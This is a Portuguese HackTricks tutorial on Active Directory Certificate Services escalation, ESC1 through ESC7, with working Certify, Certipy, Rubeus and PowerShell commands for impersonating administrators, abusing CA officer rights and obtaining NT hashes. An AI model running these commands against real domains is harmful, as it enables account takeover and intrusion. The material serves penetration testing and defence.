# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>Escalonamento de domínio do AD CS

{{#include ../../../banners/hacktricks-training.md}}


**Este é um resumo das seções sobre técnicas de escalonamento nas publicações:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Modelos de certificado mal configurados - ESC1

### <span class="translation-source-anchor" id="explanation"></span>Explicação

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Modelos de certificado mal configurados - explicação do ESC1

- **A CA corporativa concede direitos de inscrição a usuários com poucos privilégios.**
- **Não é necessária aprovação do gerente.**
- **Não são necessárias assinaturas de pessoal autorizado.**
- **Os descritores de segurança nos modelos de certificado são permissivos demais, permitindo que usuários com poucos privilégios obtenham direitos de inscrição.**
- **Os modelos de certificado são configurados para definir EKUs que facilitam a autenticação:**
  - São incluídos identificadores de Uso Estendido de Chave (EKU), como Autenticação de Cliente (OID 1.3.6.1.5.5.7.3.2), Autenticação de Cliente PKINIT (1.3.6.1.5.2.3.4), Logon de Cartão Inteligente (OID 1.3.6.1.4.1.311.20.2.2), Qualquer Finalidade (OID 2.5.29.37.0) ou nenhum EKU (SubCA).
- **O modelo permite que os solicitantes incluam um subjectAltName na Solicitação de Assinatura de Certificado (CSR):**
  - Se estiver presente, o Active Directory (AD) prioriza o subjectAltName (SAN) do certificado para verificar a identidade. Isso significa que, ao especificar o SAN em uma CSR, é possível solicitar um certificado para se passar por qualquer usuário (por exemplo, um administrador de domínio). A possibilidade de o solicitante especificar um SAN é indicada no objeto AD do modelo de certificado por meio da propriedade `mspki-certificate-name-flag`. Essa propriedade é uma máscara de bits, e a presença do sinalizador `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` permite que o solicitante especifique o SAN.

> [!CAUTION]
> Essas configurações identificam um modelo candidato a ESC1, não uma via de personificação concluída. Verifique se a entidade principal alvo pode se inscrever em uma CA que publica o modelo, se a inscrição na CA é permitida e se o certificado emitido atende às regras rigorosas de mapeamento de SID do endpoint de autenticação. KDCs atualizados podem rejeitar um UPN solicitado quando o SID do certificado não corresponde ao alvo; consulte [as orientações da Microsoft sobre mapeamento de certificados](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Direitos de inscrição concedidos a **Computadores do Domínio** podem tornar uma identidade de computador preparada elegível, mesmo quando o usuário original não pode se inscrever. Avalie separadamente os direitos da entidade principal do computador. Verifique `msPKI-Minimal-Key-Size` antes de fazer uma solicitação: um modelo que exige chaves RSA de 4096 bits rejeita o padrão de 2048 bits do cliente. Um SID alvo fornecido na solicitação pode resolver uma incompatibilidade de SID somente quando a CA e o KDC aceitam o certificado resultante e seu mapeamento; nem os sinalizadores do modelo nem uma ACE de inscrição, por si só, comprovam isso.

Às vezes, esse recurso é habilitado para permitir a geração sob demanda de certificados HTTPS ou de host por produtos ou serviços de implantação, ou por falta de compreensão.

Observa-se que criar um certificado com esta opção gera um aviso, o que não acontece quando um modelo de certificado existente (como o modelo `WebServer`, que tem `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` habilitado) é duplicado e depois modificado para incluir um OID de autenticação.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Abuso

Para **encontrar modelos de certificado vulneráveis** , pode executar:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Para **explorar esta vulnerabilidade e fazer-se passar por um administrador** , pode executar:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Em seguida, pode converter o **certificado gerado para o formato `.pfx`** e utilizá-lo para **se autenticar novamente com o Rubeus ou o certipy** :<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Os binários do Windows "Certreq.exe" e "Certutil.exe" podem ser usados para gerar o PFX: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

A enumeração dos modelos de certificado no esquema de configuração da floresta do AD, especificamente daqueles que não exigem aprovação nem assinaturas e que possuem um EKU de Autenticação de Cliente ou de Início de Sessão com Cartão Inteligente, e que têm o sinalizador `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` habilitado, pode ser efetuada executando a seguinte consulta LDAP:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Modelos de certificado mal configurados - ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Explicação

O segundo cenário de exploração é uma variação do primeiro:

1. A CA Empresarial concede direitos de inscrição a utilizadores com poucos privilégios.
2. O requisito de aprovação do gestor está desativado.
3. O requisito de assinaturas autorizadas é omitido.
4. Um descritor de segurança demasiado permissivo no modelo de certificado concede direitos de inscrição de certificados a utilizadores com poucos privilégios.
5. **O modelo de certificado está definido para incluir o EKU Qualquer Finalidade ou nenhum EKU.**

O **EKU Qualquer Finalidade** permite que um atacante obtenha um certificado para **qualquer finalidade**, incluindo autenticação de cliente, autenticação de servidor, assinatura de código, etc. A mesma **técnica utilizada para ESC3** pode ser empregada para explorar este cenário.

Os certificados **sem EKUs**, que funcionam como certificados de CA subordinada, podem ser explorados para **qualquer finalidade** e também podem **ser usados para assinar novos certificados**. Assim, um atacante poderia especificar EKUs ou campos arbitrários nos novos certificados utilizando um certificado de CA subordinada.

No entanto, os novos certificados criados para **autenticação de domínio** não funcionarão se a CA subordinada não for confiável pelo objeto **`NTAuthCertificates`** , que é a configuração predefinida. Ainda assim, um atacante pode criar **novos certificados com qualquer EKU** e valores de certificado arbitrários. Estes podem ser potencialmente **explorados** para uma ampla variedade de finalidades (por exemplo, assinatura de código, autenticação de servidor, etc.) e podem ter implicações significativas para outras aplicações na rede, como SAML, AD FS ou IPSec.<sup>[[6]](#references)</sup>

Para enumerar os modelos que correspondem a este cenário no esquema de configuração da floresta do AD, pode executar a seguinte consulta LDAP:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Modelos de agente de inscrição mal configurados - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Explicação

Este cenário é semelhante ao primeiro e ao segundo, mas **abusando** de uma **EKU diferente** (Agente de Solicitação de Certificado) e de **2 modelos diferentes** (portanto, há 2 conjuntos de requisitos),

A **EKU de Agente de Solicitação de Certificado** (OID 1.3.6.1.4.1.311.20.2.1), conhecida como **Agente de Inscrição** na documentação da Microsoft, permite que uma entidade **solicite** um **certificado** **em nome de outro usuário**.

O **“agente de inscrição”** solicita um **modelo** desse tipo e usa o **certificado resultante para coassinar uma CSR em nome do outro usuário**. Em seguida, **envia** a **CSR coassinada** à CA, solicitando um **modelo** que **permita “solicitar em nome de”**, e a CA responde com um **certificado pertencente ao “outro” usuário**.<sup>[[6]](#references)</sup>

**Requisitos 1:**

- A CA corporativa concede direitos de inscrição a usuários com poucos privilégios.
- A exigência de aprovação do gerente foi omitida.
- Não há exigência de assinaturas autorizadas.
- O descritor de segurança do modelo de certificado é excessivamente permissivo, concedendo direitos de inscrição a usuários com poucos privilégios.
- O modelo de certificado inclui a EKU de Agente de Solicitação de Certificado, permitindo solicitar outros modelos de certificado em nome de outras entidades.

**Requisitos 2:**

- A CA corporativa concede direitos de inscrição a usuários com poucos privilégios.
- A aprovação do gerente é ignorada.
- Um modelo de destino da versão 1 pode aceitar um agente de inscrição sem os controles granulares mais recentes de política de emissão; para a versão 2 ou posterior, avalie os requisitos de emissão da política de aplicação e as assinaturas autorizadas, em vez de excluir o modelo apenas com base na versão.
- Uma EKU definida no modelo de certificado permite a autenticação no domínio.
- As restrições para agentes de inscrição não são aplicadas na CA.

O modelo de destino também deve ser publicado pela CA escolhida, permitir que a conta de destino se inscreva e oferecer suporte ao uso pretendido para autenticação no domínio. Verifique os atributos de assunto/SAN exigidos nessa conta; por exemplo, um modelo que cria um assunto usando o endereço de e-mail do AD não pode emitir um certificado para uma conta sem o valor `mail` exigido. Um certificado de agente, por si só, não atende a esses requisitos do modelo de destino.

### <span class="translation-source-anchor" id="abuse-1"></span>Abuso

Você pode usar [**Certify**](https://github.com/GhostPack/Certify) ou [**Certipy**](https://github.com/ly4k/Certipy) para explorar esse cenário:<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

As CAs corporativas podem restringir os **usuários** autorizados a **obter** um **certificado de agente de inscrição**, os modelos nos quais os **agentes** de inscrição podem se inscrever e as **contas** em nome das quais o agente de inscrição pode atuar. Isso é feito abrindo o `certsrc.msc` **snap-in**, **clicando com o botão direito na CA**, **clicando em Propriedades** e, em seguida, **navegando** até a guia “Agentes de inscrição”.

No entanto, observa-se que a configuração **padrão** das CAs é “**Não restringir agentes de inscrição**”. Quando os administradores habilitam a restrição de agentes de inscrição, definindo-a como “Restringir agentes de inscrição”, a configuração padrão continua extremamente permissiva. Ela permite que **Todos** se inscrevam em todos os modelos como qualquer pessoa.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>PoCs do PowerShell exclusivos do Windows com Certi-Bhai

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) demonstra ESC1 e ESC2/ESC3 sem Certify ou Certipy. Os scripts criam uma chave RSA de 2048 bits exportável com a API COM `X509Enrollment`, criam uma solicitação PKCS#10, descobrem o primeiro `pKIEnrollmentService` por LDAP e a enviam por meio de `CertificateAuthority.Request`, instalam a resposta em `Cert:\CurrentUser\My` e exportam um PFX codificado em Base64. O script ESC1 adiciona um SAN UPN escolhido pelo invasor (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, valor `0xb`), enquanto os scripts ESC2/ESC3 usam o primeiro certificado para assinar uma solicitação PKCS#7 em nome de outra pessoa.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Os scripts exibem o Base64 do **PFX**, que inclui a chave privada, para uso direto com Rubeus. Não o substitua por `[Convert]::ToBase64String($cert.RawData)`: `RawData` codifica apenas o certificado público e não pode assinar a solicitação PKINIT.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Controle de acesso vulnerável a modelos de certificado - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Explicação**

O **descritor de segurança** dos **modelos de certificado** define as **permissões** que **principais do AD** específicos possuem em relação ao modelo.

Se um **invasor** possuir as **permissões** necessárias para **alterar** um **modelo** e **introduzir** quaisquer **configurações incorretas exploráveis** descritas nas **seções anteriores**, será possível facilitar a elevação de privilégios.

As permissões relevantes aplicáveis a modelos de certificado incluem:<sup>[[6]](#references)</sup>

- **Owner:** concede controle implícito sobre o objeto, permitindo modificar quaisquer atributos.
- **FullControl:** concede autoridade total sobre o objeto, incluindo a capacidade de alterar quaisquer atributos.
- **WriteOwner:** permite alterar o proprietário do objeto para um principal sob o controle do invasor.
- **WriteDacl:** permite ajustar os controles de acesso, podendo conceder FullControl ao invasor.
- **WriteProperty:** autoriza a edição de quaisquer propriedades do objeto.

Verifique também a DACL do contêiner `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`. Uma ACE `CreateChild` aplicável, cujo escopo seja a classe [`pKICertificateTemplate`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c), ou o controle total amplo, é uma opção para criar um novo objeto de modelo. [A documentação da Microsoft](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) informa que o contêiner armazena esses objetos de modelo. Verifique as ACEs de negação correspondentes e a herança antes de decidir se a criação é efetiva. Um modelo criado não emite um certificado por si só: uma CA precisa publicá-lo, o principal solicitante precisa ter acesso para inscrição, e o certificado deve ser mapeado para a identidade pretendida no endpoint de autenticação.

### <span class="translation-source-anchor" id="abuse-2"></span>Abuso

Para identificar principais com direitos de edição em modelos e outros objetos PKI, enumere usando Certify:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Um exemplo de escalonamento de privilégios semelhante ao anterior:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 ocorre quando um usuário tem privilégios de gravação em um modelo de certificado. Isso pode, por exemplo, ser explorado para sobrescrever a configuração do modelo de certificado e torná-lo vulnerável a ESC1.

Um modelo que já permite ao inscrito fornecer o sujeito, mas tem apenas o uso Autenticação de Servidor, não é, por si só, um modelo de logon de usuário. Com direitos efetivos de controle do modelo, um invasor poderia alterar os EKUs de autenticação ou as políticas de aplicativo antes de solicitar um certificado; [A Microsoft documenta a finalidade de entrada do EKU Smartcard Logon](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Verifique se uma CA publica o modelo modificado, se o solicitante pode se inscrever, se os requisitos de aprovação/assinatura foram atendidos e se o certificado emitido é mapeado para a conta pretendida. Em particular, [controladores de domínio corrigidos no modo Full Enforcement](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) rejeitam certificados sem mapeamento forte; adicionar uma UPN de destino a uma solicitação não contorna esse requisito.

Como podemos ver no caminho acima, somente `JOHNPC` tem esses privilégios, mas nosso usuário `JOHN` tem a nova relação `AddKeyCredentialLink` com `JOHNPC`. Como essa técnica está relacionada a certificados, também implementei esse ataque, conhecido como [Credenciais Shadow](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab).<sup>[[8]](#references)</sup> Aqui está uma pequena prévia do comando `shadow auto` do Certipy para recuperar o hash NT da vítima.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

O **Certipy** pode sobrescrever a configuração de um modelo de certificado com um único comando. Por **padrão**, o Certipy **sobrescreverá** a configuração para torná-la **vulnerável a ESC1**. Também podemos especificar o parâmetro **`-save-old` para salvar a configuração antiga**, o que será útil para **restaurar** a configuração após nosso ataque.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Controle de acesso vulnerável a objetos PKI - ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Explicação

A extensa rede de relações interconectadas baseadas em ACLs, que inclui vários objetos além dos modelos de certificado e da autoridade de certificação, pode afetar a segurança de todo o sistema AD CS. Esses objetos, que podem afetar significativamente a segurança, incluem:

- O objeto de computador do AD do servidor da CA, que pode ser comprometido por mecanismos como S4U2Self ou S4U2Proxy.
- O servidor RPC/DCOM do servidor da CA.
- Qualquer objeto ou contêiner descendente do AD dentro do caminho específico do contêiner `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Esse caminho inclui, entre outros, contêineres e objetos como o contêiner Certificate Templates, o contêiner Certification Authorities, o objeto NTAuthCertificates e o contêiner Enrollment Services.

A segurança do sistema PKI pode ser comprometida se um invasor com poucos privilégios conseguir assumir o controle de qualquer um desses componentes críticos.<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Explicação

O tema abordado na [**publicação da CQure Academy**](https://cqureacademy.com/blog/enhanced-key-usage) também trata das implicações do sinalizador **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , conforme descrito pela Microsoft. Essa configuração, quando ativada em uma Autoridade de Certificação (CA), permite a inclusão de **valores definidos pelo usuário** no **nome alternativo do sujeito** em **qualquer solicitação**, inclusive nas criadas a partir do Active Directory®. Consequentemente, essa configuração permite que um **invasor** se inscreva por meio de **qualquer modelo** configurado para **autenticação** de domínio — especificamente, aqueles disponíveis para inscrição de usuários **sem privilégios** , como o modelo padrão de Usuário. Assim, é possível obter um certificado que permita ao invasor se autenticar como administrador de domínio ou como **qualquer outra entidade ativa** no domínio.<sup>[[9]](#references)</sup>

**Observação**: a abordagem para acrescentar **nomes alternativos** a uma Solicitação de Assinatura de Certificado (CSR), por meio do argumento `-attrib "SAN:"` no `certreq.exe` (referido como “Pares nome-valor”), **difere** da estratégia de exploração de SANs no ESC1. Aqui, a diferença está em **como as informações da conta são encapsuladas** — em um atributo do certificado, e não em uma extensão.

### <span class="translation-source-anchor" id="abuse-3"></span>Abuso

Para verificar se a configuração está ativada, as organizações podem usar o seguinte comando com `certutil.exe`:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Essa operação usa essencialmente o **acesso remoto ao registro**; portanto, uma abordagem alternativa seria:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Ferramentas como [**Certify**](https://github.com/GhostPack/Certify) e [**Certipy**](https://github.com/ly4k/Certipy) são capazes de detectar essa configuração incorreta e explorá-la:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Para alterar essas configurações, supondo que se tenham privilégios de **administrador de domínio** ou equivalentes, é possível executar o seguinte comando em qualquer estação de trabalho:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Para desativar essa configuração no seu ambiente, o sinalizador pode ser removido com:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Após as atualizações de segurança de maio de 2022, os novos **certificados** emitidos conterão uma **extensão de segurança** que incorpora a propriedade **`objectSid` do solicitante**. No ESC1, esse SID é derivado do SAN especificado. No entanto, no **ESC6**, o SID corresponde ao **`objectSid` do solicitante**, não ao SAN.\
> Para explorar o ESC6, é essencial que o sistema seja vulnerável ao ESC10 (mapeamentos de certificados fracos), que prioriza o **SAN em vez da nova extensão de segurança**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Controle de acesso vulnerável da Autoridade de Certificação - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Ataque 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Explicação

O controle de acesso de uma autoridade de certificação é mantido por meio de um conjunto de permissões que regem as ações da CA. Essas permissões podem ser consultadas acessando `certsrv.msc`, clicando com o botão direito do mouse em uma CA, selecionando Propriedades e, em seguida, acessando a guia Segurança. Além disso, é possível enumerar as permissões usando o módulo PSPKI com comandos como:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Isso fornece informações sobre os principais direitos, a saber, **`ManageCA`** e **`ManageCertificates`**, correspondentes, respectivamente, às funções de “administrador da CA” e “gerente de certificados”.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Abuso

Ter direitos **`ManageCA`** em uma autoridade de certificação permite que o principal manipule as configurações remotamente usando o PSPKI. Isso inclui alternar o sinalizador **`EDITF_ATTRIBUTESUBJECTALTNAME2`** para permitir a especificação de SAN em qualquer modelo, um aspecto crucial da escalada de domínio.

A simplificação desse processo é possível com o uso do cmdlet **Enable-PolicyModuleFlag** do PSPKI, permitindo modificações sem interação direta com a interface gráfica.

Ter direitos **`ManageCertificates`** facilita a aprovação de solicitações pendentes, contornando efetivamente a proteção de "aprovação do gerente de certificados da CA".

Uma combinação dos módulos **Certify** e **PSPKI** pode ser usada para solicitar, aprovar e baixar um certificado:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Ataque 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Explicação

> [!WARNING]
> No **ataque anterior** , as permissões **`Manage CA`** foram usadas para **habilitar** o sinalizador **EDITF_ATTRIBUTESUBJECTALTNAME2** para realizar o **ataque ESC6**, mas isso não terá efeito até que o serviço da CA (`CertSvc`) seja reiniciado. Quando um usuário tem o direito de acesso `Manage CA`, também tem permissão para **reiniciar o serviço**. No entanto, isso **não significa que o usuário possa reiniciar o serviço remotamente**. Além disso, o **ESC6 pode não funcionar imediatamente** na maioria dos ambientes com patches instalados, devido às atualizações de segurança de maio de 2022.

Por isso, outro ataque é apresentado aqui.

Perquisites:

- Apenas a permissão **`ManageCA`**
- Permissão **`Manage Certificates`** (pode ser concedida a partir de **`ManageCA`**)
- O modelo de certificado **`SubCA`** precisa estar **habilitado** (pode ser habilitado a partir de **`ManageCA`**)

A técnica se baseia no fato de que usuários com os direitos de acesso `Manage CA` _e_ `Manage Certificates` podem **emitir solicitações de certificado reprovadas**. O modelo de certificado **`SubCA`** é **vulnerável ao ESC1**, mas **somente administradores** podem se inscrever no modelo. Assim, um **usuário** pode **solicitar** inscrição no **`SubCA`** — o que será **negado** —, mas **depois o gerente poderá emitir o certificado**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Abuso

Você pode **conceder a si mesmo o direito de acesso `Manage Certificates`** , adicionando seu usuário como um novo agente.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

O modelo **`SubCA`** pode ser **habilitado na CA** com o parâmetro `-enable-template`. Por padrão, o modelo `SubCA` está habilitado.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

Se cumprimos os pré-requisitos para este ataque, podemos começar por **solicitar um certificado com base no modelo `SubCA`**.

**Esta solicitação será negada**, mas guardaremos a chave privada e anotaremos o ID da solicitação.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

Com as nossas permissões **`Manage CA` e `Manage Certificates`**, podemos então **emitir a solicitação de certificado recusada** com o comando `ca` e o parâmetro `-issue-request <request ID>`.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

E, por fim, podemos **obter o certificado emitido** com o comando `req` e o parâmetro `-retrieve <request ID>`.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Ataque 3 – Abuso da extensão Manage Certificates (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Explicação

Além dos abusos clássicos de ESC7 (habilitar atributos EDITF ou aprovar solicitações pendentes), o **Certify 2.0** revelou uma nova primitiva que requer apenas a função *Manage Certificates* (também conhecida como **Certificate Manager / Officer**) na CA empresarial.<sup>[[3]](#references)</sup>

O método RPC `ICertAdmin::SetExtension` pode ser executado por qualquer principal que tenha a permissão *Manage Certificates*.  Embora o método fosse tradicionalmente usado por CAs legítimas para atualizar extensões em solicitações **pendentes** , um atacante pode abusar dele para **acrescentar uma extensão de certificado não padrão** (por exemplo, um OID personalizado de política de emissão de certificado, como `1.1.1.1`) a uma solicitação que aguarda aprovação.

Como o modelo visado **não define um valor padrão para essa extensão**, a CA NÃO substituirá o valor controlado pelo atacante quando a solicitação for finalmente emitida. Portanto, o certificado resultante contém uma extensão escolhida pelo atacante, que pode:

* Atender aos requisitos de política de aplicativo/emissão de outros modelos vulneráveis (levando à escalada de privilégios).
* Injetar EKUs ou políticas adicionais que concedam ao certificado uma confiança inesperada em sistemas de terceiros.

Em resumo, *Manage Certificates* — anteriormente considerada a metade “menos poderosa” de ESC7 — agora pode ser usada para uma escalada completa de privilégios ou persistência de longo prazo, sem alterar a configuração da CA nem exigir o direito mais restritivo *Manage CA* .

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Abusando da primitiva com Certify 2.0

1. **Envie uma solicitação de certificado que permaneça *pendente*.** Isso pode ser garantido usando um modelo que exige aprovação do gerente:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Acrescente uma extensão personalizada à solicitação pendente** usando o novo comando `manage-ca`:
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   Se o modelo ainda não definir a extensão Certificate Issuance Policies, o valor acima será mantido após a emissão.

3. **Emita a solicitação** (se a sua função também tiver direitos de aprovação *Manage Certificates* ) ou aguarde a aprovação de um operador. Depois de emitido, baixe o certificado:
